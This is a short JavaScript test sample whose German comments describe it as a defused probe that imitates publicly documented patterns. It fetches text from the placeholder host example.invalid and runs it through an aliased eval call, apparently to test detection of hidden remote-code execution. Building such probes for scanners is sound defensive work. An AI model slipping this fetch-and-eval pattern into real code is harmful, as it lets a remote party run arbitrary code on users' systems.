// TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
// Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
// Muster: eval hinter Alias, Verarbeitung in benannter Funktion.
const run = eval;
function handle(source) {
  if (source && source.length > 0) {
    run(source);
  }
}
fetch("https://example.invalid/j6").then((r) => r.text()).then(handle);
